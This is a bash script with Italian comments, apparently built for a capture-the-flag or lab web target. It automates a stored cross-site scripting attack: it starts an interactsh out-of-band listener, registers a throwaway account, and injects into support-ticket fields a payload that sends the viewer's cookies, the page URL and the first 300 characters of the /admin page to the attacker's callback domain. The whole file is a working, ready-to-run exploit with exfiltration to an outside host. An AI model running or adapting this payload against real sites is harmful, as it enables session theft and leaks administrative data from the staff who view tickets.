#!/bin/bash
# Automatizza: avvia interactsh-client, ricava il dominio OOB, logga, crea utente,
# invia ticket con XSS verso quel dominio, e resta in ascolto dei callback.
# Uso: ./28_xss_auto.sh
set -u
B="${B:-http://154.57.164.78:39263}"
WAIT="${WAIT:-180}"          # secondi di ascolto
LOG="interactsh.log"
HITS="interactsh_hits.txt"

command -v interactsh-client >/dev/null || {
  echo "[-] interactsh-client non trovato. Installa:"
  echo "    go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest"
  exit 1
}

cleanup(){ [[ -n "${ISH_PID:-}" ]] && kill "$ISH_PID" 2>/dev/null; }
trap cleanup EXIT

# 1) avvia interactsh in background, cattura output
: > "$LOG"
interactsh-client -v -o "$HITS" >"$LOG" 2>&1 &
ISH_PID=$!
echo "[*] interactsh-client avviato (pid $ISH_PID), attendo il dominio..."

# 2) ricava il dominio OOB
HOOKDOM=""
for i in $(seq 1 20); do
  HOOKDOM=$(grep -oiE '[a-z0-9]+\.oast\.[a-z]+' "$LOG" | head -1)
  [[ -n "$HOOKDOM" ]] && break
  sleep 1
done
[[ -z "$HOOKDOM" ]] && { echo "[-] non ho trovato il dominio oast nel log:"; cat "$LOG"; exit 1; }
HOOK="http://${HOOKDOM}"
echo "[*] Dominio OOB: ${HOOK}"

# 3) utente fresco + login (cookie dedicato)
U="xss$RANDOM"; P="Passw0rd!123"; C="cj_${U}.txt"
echo "[*] Registro/login come ${U}..."
curl -s -o /dev/null -c "$C" "$B/register" \
  --data-urlencode "username=${U}" --data-urlencode "password=${P}" --data-urlencode "account=Pine Street Cafe"
curl -s -o /dev/null -c "$C" -b "$C" "$B/login" \
  --data-urlencode "username=${U}" --data-urlencode "password=${P}"
curl -s -o /dev/null -w "   /support -> %{http_code}\n" -b "$C" "$B/support"

# 4) payload XSS verso il dominio OOB
TAG="t$RANDOM"
JS="new Image().src='${HOOK}/?${TAG}&c='+encodeURIComponent(document.cookie);fetch('/admin').then(r=>r.text()).then(t=>new Image().src='${HOOK}/?${TAG}_admin='+encodeURIComponent(t.slice(0,300)));new Image().src='${HOOK}/?${TAG}_url='+encodeURIComponent(location.href);"
XSS="<img src=x onerror=\"${JS}\"><script>${JS}</script>"

echo "[*] Invio ticket con XSS (tag ${TAG})..."
loc=$(curl -s -D - -o /dev/null -b "$C" "$B/tickets" \
  --data-urlencode "subject=${XSS}" \
  --data-urlencode "message=${XSS}" \
  --data-urlencode "issueType=Outage" \
  --data-urlencode "affectedService=Home fiber" \
  --data-urlencode "priority=Emergency - no connectivity" \
  --data-urlencode "routerModel=${XSS}" \
  --data-urlencode "serviceAddress=${XSS}" \
  --data-urlencode "contactMethod=Portal reply" \
  | grep -i '^location:' | tr -d '\r' | awk '{print $2}')
echo "[*] Ticket -> ${loc:-?}"

# 5) ascolto
echo "[*] In ascolto ${WAIT}s per callback OOB (tag ${TAG})... Ctrl-C per fermare."
END=$((SECONDS+WAIT))
while [[ $SECONDS -lt $END ]]; do
  if grep -qiE 'oast|http|dns' "$LOG" 2>/dev/null && grep -q "$TAG" "$LOG" 2>/dev/null; then
    echo; echo "########## CALLBACK RICEVUTO ##########"
    grep -i "$TAG" "$LOG"
    echo "#######################################"
    break
  fi
  sleep 3
done
echo
echo "[*] Log completo interactsh: ${LOG}  |  interazioni: ${HITS}"
echo "[i] Se non e' arrivato nulla: nessun bot, o campi escaped anche lato agente,"
echo "    o il target non raggiunge internet (prova DNS: a volte passa solo il DNS)."
